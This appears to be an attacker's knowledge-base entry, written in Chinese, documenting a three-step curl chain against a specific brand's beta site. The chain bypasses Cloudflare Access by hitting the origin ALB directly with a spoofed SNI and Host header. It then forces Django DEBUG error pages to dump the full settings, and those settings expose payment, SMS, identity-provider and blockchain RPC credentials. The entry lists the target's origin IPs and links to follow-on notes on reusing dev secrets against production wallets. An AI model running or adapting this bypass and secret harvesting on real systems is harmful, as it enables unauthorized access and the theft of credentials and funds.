# Cloudflare Access 边缘门禁 + 源站 ALB Host 头路由 的绕过链

## 一句话
`beta.<brand>.com` 只由 Cloudflare Access 在 **边缘** 保护，源站在 dev 集群 AWS ALB 上按 `Host` 头路由且 Django `ALLOWED_HOSTS = ['*']`。
直连 ALB、用 ALB 证书里的任意域名做 SNI、把 `Host` 覆盖成被保护域名 ⇒ 完全跳过 Access，拿到真实应用（DEBUG=True），进而 dump 全量 Settings 与 URLconf。

> 本条只记录"**怎么到达**"这一步。到达之后的 Django DEBUG 抽取手法（`/__error__/<code>/` → technical 500、DEBUG 404 → URLconf、Django 的键名掩码规则）见知识库 **id=968**，不要重复实现。

## 前置条件
1. 目标域名被 Cloudflare Access 保护：裸访问 302 到 `https://<tenant>.cloudflareaccess.com/cdn-cgi/access/login/...`
2. 已定位源站 ALB 的 IP（本目标为 dev 集群 ingress：`3.151.145.125`，同族还有 `3.150.26.31`、`18.117.64.110`）
3. 该 ALB 的 TLS 证书覆盖至少一个我们知道的域名（用于 SNI 握手），本目标为 `og-cms.<env>.<region>.<brand>.pro`
4. 执行机若有系统代理，**必须** `--noproxy '*'`：代理会按 Host/域名分回 CF 边缘，看到的是 Access 登录页，会误判为"绕不过"
5. 全程零凭据、零 Cookie

## 三步复现

### 0) 基线：确认是 Access 而非普通 CF 代理
```bash
curl -sk --noproxy '*' -o /dev/null -D - https://beta.<brand>.com/ \
  | grep -iE '^(HTTP|location|server)'
# HTTP/2 302
# location: https://<tenant>.cloudflareaccess.com/cdn-cgi/access/login/beta.<brand>.com?kid=<REDACTED>
# server: cloudflare
```

### 1) 绕边缘：SNI 用 ALB 证书域名，Host 头用被保护域名
```bash
IP=<ORIGIN_ALB_IP>
SNI=og-cms.mt-dev.ue2.<brand>.pro      # 该 ALB 证书内任一域名
HOST=beta.<brand>.com                  # 被 CF Access 保护的域名

curl -sk --noproxy '*' --resolve $SNI:443:$IP -H "Host: $HOST" \
     -o /dev/null -D - https://$SNI/
# HTTP/2 302
# location: /casino/
# x-trace-id: ...
# x-geo-blocked: ...
```
判据：出现**应用侧**头（`x-trace-id` / `x-geo-blocked` / 业务 302/200/JSON），
而不是 `cloudflareaccess.com` 的登录跳转，也不是 CF 的错误页。

反证（常见误判）：
- 仍是 302 到 cloudflareaccess.com ⇒ 请求其实走了代理/或该 IP 并非源站
- 502/503/默认 vhost ⇒ 该 ALB 不承载这个 Host，换 IP 或换 Host 组合
- TLS 直接 RST ⇒ SNI 不在该 ALB 证书内

### 2) 判应用是否 DEBUG=True 且不校验 Host
```bash
curl -sk --noproxy '*' --resolve $SNI:443:$IP -H "Host: $HOST" \
     -o nf.html -w '%{http_code} %{size_download}\n' \
     "https://$SNI/zzz-nonexistent-<rand>/"
# 期望 404，body 含 "Django tried these URL patterns, in this order:"
```
说明 `ALLOWED_HOSTS` 里允许该 Host（本目标为 `['*']`），且 DEBUG 打开。

### 3) 打错误预览路由，落 technical 500
```bash
for c in 400 403 404 405 500; do
  curl -sk --noproxy '*' --resolve $SNI:443:$IP -H "Host: $HOST" --compressed \
       -o err_$c.html -w "$c -> %{http_code} %{size_download}\n" \
       "https://$SNI/__error__/$c/"
done
```
本目标结果：

| 路径 | 结果 | 说明 |
|---|---|---|
| `/__error__/400/` | **HTTP 500，407851 B**，title `TemplateDoesNotExist` | 命中，落 technical 500（`config.settings.dev`） |
| `/__error__/500/` | 自定义小页（KB 级） | 该 handler 有模板，不泄露 |
| `/admin/login/` | HTTP 500 `DoesNotExist`，Local vars 回显 `django_site` 域名清单 | 次级情报：本环境内所有站点域名 |
| `/zzz-nonexistent-14643/` | 404，列出完整 URL patterns | 路由表全图 |

URLconf 中可见的顶级命名空间（<brand> 侧）：`admin/ accounts/ api/ api/v0/ api/v1/acquisition/ api/v1/verification/ api/v1/content/ api/v1/collectibles/ api/player/ rewards/ workers/ partners/ casino/ sports/ collectibles/ support/ concierge/ mail/ cdn/images/<hash>/ __sandbox/newsroom/ __error__/400/ api/docs/schema.json`。

### 4) 抽字段与产物
```bash
grep -aoE '^[A-Z][A-Z0-9_]{2,} = .*' err_400.html | sed 's/<[^>]*>//g' > settings_dump.txt
wc -l settings_dump.txt     # 本目标 957 项
```
本目标泄露的字段类别（值一律脱敏）：

```
SETTINGS_MODULE = config.settings.dev
DEBUG = True
ALLOWED_HOSTS = ['*']
DATABASES.default.HOST  = mt-dev-ue2-proxy.proxy-<REDACTED>.us-east-2.rds.amazonaws.com
CELERY_BROKER_URL / CLICKHOUSE_* / REDIS_*  = <内部服务地址>
S3 / AWS_*                                  = <REDACTED>
OKTA_CLIENT_ID                              = <REDACTED>
PAYMENTIQ_* (merchant)                      = <REDACTED>
TWILIO_ACCOUNT_SID / TWILIO_VERIFY_SERVICE_SID = <REDACTED>
ETHEREUM_RPC_URL / BSC / XRP / SOLANA RPC   = https://<node>.quiknode.pro/<REDACTED>/   ← 4 把明文 key
MT_PAYMENTS_URL / 内部 payments 服务        = <内部 DNS:PORT>
```

> 经验：Django 只按**键名**掩码 `SECRET_KEY` / `*API_KEY*` / `*PASSWORD*` / `*TOKEN*`；
> 嵌在值里的 `*_SID`、RPC URL 里的 key 段、JSON 字符串内部的 `private_key` 一律原文回显。

## 影响面：这是"共享 dev 实例"，不是孤例
把本 dump 与同族 `app-beta.<brand>.com` 的同类 dump 逐项 diff：**954 vs 957 项，仅 13 项不同，`SETTINGS_MODULE` 相同（`config.settings.dev`）**。
⇒ 多个域名背后是**同一个 dev Django 实例**，dev 侧第三方凭据（OKTA / PaymentIQ / Twilio / 4 个 RPC key / DB）是**全域名复用**的。
这类凭据的下一步价值见 kb id=1041（dev 侧 Keycloak confidential client 的 client_secret 在生产 realm 仍有效，可换服务账号令牌打生产 PAM 钱包）。

## 判据汇总
- 成立：`--resolve`+`Host` 覆盖后得到应用侧响应（业务跳转/`x-trace-id`），且 `Host` 与 DNS 解析目标不一致
- 成立（泄露）：某个 `/__error__/<code>/` 返回 `HTTP 500` + 数十万字节 + `TemplateDoesNotExist`
- 不成立：始终 302 到 `cloudflareaccess.com`；或返回 `server: cloudflare` 的 CF 页面

## 失败常见原因（按出现频率）
1. **没加 `--noproxy '*'`** —— 代理把请求送回 CF 边缘，永远看到 Access 登录页（这是本条最高频的假阴性）
2. SNI 与被保护域名混用：SNI 必须是**该 ALB 证书覆盖**的域名，Host 才是业务域名，两者故意不同
3. 拿到了错误的 ALB（同品牌不同 env/region，prod 与 dev 各有 ingress）
4. 只试了 `/__error__/500/`，而该状态码有自定义模板 → 必须枚举 400/403/404/405
5. ALB 前置还有安全组按源 IP 白名单（只放 Cloudflare 段）→ 直连不可达，需从同 VPC 内被攻陷主机发起

## 产物与脱敏
原始响应（含真实凭据）落盘后立即脱敏，不要把 `<REDACTED>` 换回真值写进知识库/工单。
